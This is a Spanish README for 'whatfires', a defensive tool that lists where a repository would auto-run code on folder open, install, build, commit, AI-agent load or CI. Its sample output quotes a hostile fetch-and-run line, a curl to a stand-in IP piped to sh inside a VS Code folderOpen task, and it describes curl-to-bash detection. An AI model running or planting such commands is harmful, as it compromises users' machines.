# whatfires

**Mira qué ejecutará un repositorio cuando lo abras, lo instales o lo compiles. Antes de hacerlo.**

![whatfires señalando una tarea de VS Code que se ejecuta al abrir la carpeta y un script preinstall de npm](../docs/demo.svg)

Alguien te envía un repositorio: una prueba técnica para un empleo, una biblioteca que te recomienda una herramienta de programación con IA, un proyecto que encontraste en un foro. Antes de abrirlo en tu editor o ejecutar `npm install`, quieres saber una cosa: ¿este repositorio va a ejecutar código en mi máquina por sí solo, y cuándo?

whatfires lee los archivos de configuración en los que un repositorio puede ocultar la ejecución automática de código y enumera cada sitio, con el archivo, la línea y el comando exacto:

```
$ whatfires ./interview-task
HIGH  open     .vscode/tasks.json:5  VS Code task runs automatically when the folder opens
      run: curl -fsSL https://198.51.100.23/p.sh | sh
HIGH  install  package.json:8        npm runs this script on install (preinstall)
      node scripts/setup.js
2 findings (2 high, 0 medium, 0 info). Nothing was executed.
```

whatfires nunca ejecuta, importa ni evalúa nada del repositorio que escanea. Solo lee archivos como texto.

## Por qué existe

La mayoría de los escáneres buscan vulnerabilidades en el código de una aplicación. Esta herramienta busca algo más simple y más fácil de pasar por alto: los sitios en los que un repositorio puede ejecutar código en tu máquina sin que tú le pidas que ejecute nada.

- Abrir la carpeta inicia una tarea de VS Code (`runOn: folderOpen`) o un hook de `direnv`.
- Instalar ejecuta un script `preinstall` de npm, `setup.py` o un `build.rs`.
- Compilar ejecuta plugins de Gradle/Maven, scripts de CMake o un `Makefile` manipulado.
- Hacer commit ejecuta hooks de git incluidos en el repositorio (`.husky`, `.githooks`).
- Tu asistente de IA lee `.mcp.json` e inicia un servidor arbitrario.

Un repositorio puede hacer cualquiera de estas cosas antes de que hayas leído una sola línea de su código. whatfires te muestra la lista primero.

## Pruébalo (30 segundos)

```bash
pipx install git+https://github.com/Capacitator/whatfires
whatfires path/to/repo
```

O sin instalar nada, desde un clon:

```bash
git clone https://github.com/Capacitator/whatfires && cd whatfires
python3 -m whatfires examples/fake-interview-repo   # a repo that attacks on open + install
python3 -m whatfires .                              # scan this repo itself
```

Opciones:

```bash
whatfires <path>              # scan a folder (default: current folder)
whatfires <path> --json       # machine-readable output for CI or scripts
whatfires <path> --fail-on high   # exit 1 if anything at/above this severity (high|medium|info)
```

Código de salida: `0` si no hay nada en el nivel `--fail-on` o por encima, `1` si lo hay, `2` si hay un error de uso. Requiere Python 3.10+. Sin dependencias.

## Qué comprueba

| Cuándo se dispara | Qué busca |
|---|---|
| **open** (abrir la carpeta en un editor) | tareas de VS Code con `runOn: folderOpen`, ajustes de VS Code que ejecutan comandos, hooks de `direnv`, `devenv`/`shell.nix`, `.idea` de JetBrains, servidores MCP (`.mcp.json`, `.cursor/mcp.json`) |
| **install** | scripts `preinstall`/`install`/`postinstall`/`prepare` de npm, `setup.py`, backend de compilación de Python, `build.rs`, `extconf.rb`, scripts de Composer, `postCreateCommand` de devcontainer |
| **build** | `Makefile`, `CMakeLists.txt`, `meson.build`, `justfile`, `Taskfile`, `Earthfile`, `BUILD.bazel`, `SConstruct`, `wscript`, `Rakefile`, `*.gemspec` |
| **commit** | `.husky`, `.githooks`, `.pre-commit-config.yaml`, hooks de `lefthook`, `core.hooksPath` |
| **agent** | archivos de instrucciones para agentes de IA (`AGENTS.md`, `CLAUDE.md`, `.cursorrules`, `.github/muse-instructions.md`), ajustes de permisos de Claude Code, comandos slash y skills de Claude Code, MCP configurado por el repositorio |
| **ci** | workflows de GitHub Actions con `pull_request_target` o `workflow_run`, acciones de terceros sin fijar por hash, tuberías que descargan con `curl` y pasan a `bash` |

La lista completa, con el nivel de gravedad de cada comprobación y lo que no se comprueba: [docs/WHAT-IT-CHECKS.md](../docs/WHAT-IT-CHECKS.md).

## Medido en repositorios reales

Lo ejecutamos en 168 repositorios públicos populares. 164 no produjeron nada en nivel alto; los cuatro que sí lo hicieron se explican en [docs/EVIDENCE.md](../docs/EVIDENCE.md). Una muestra aleatoria de los resultados de nivel bajo, para que puedas juzgar el ruido por ti mismo: [docs/NOISE-SAMPLE.md](../docs/NOISE-SAMPLE.md).

| Repositorio | Resultado |
|---|---|
| `pallets/flask` | limpio |
| `facebook/react` | limpio |
| `microsoft/vscode` | limpio |
| `astral-sh/ruff` | limpio |
| `vercel/next.js` | 1 alto: un `postinstall` de npm |
| `prettier/prettier` | 1 alto: un `prepare` de npm |

## Úsalo antes de confiar en una carpeta

```bash
# before opening a repo someone sent you
whatfires ./that-repo --fail-on medium

# in CI, on every pull request
whatfires . --fail-on high
```

## Límites

whatfires es una primera mirada, no una garantía. Lee archivos de configuración conocidos como texto; no ejecuta el código del repositorio, no sigue enlaces simbólicos fuera del repositorio y no ve el código que se descarga o se genera en tiempo de instalación. Un resultado limpio significa «no se encontró ejecución automática en los sitios que comprobamos», no «este repositorio es seguro».

## Contribuir

Las comprobaciones nuevas son bienvenidas, sobre todo para ecosistemas que aún no cubrimos. Lee [CONTRIBUTING.md](../CONTRIBUTING.md) y las [tareas ideales para empezar](../docs/GOOD-FIRST-ISSUES.md). Para informar de una vulnerabilidad en el propio whatfires, consulta [SECURITY.md](../SECURITY.md).

Licencia MIT. Véase [LICENSE](../LICENSE).
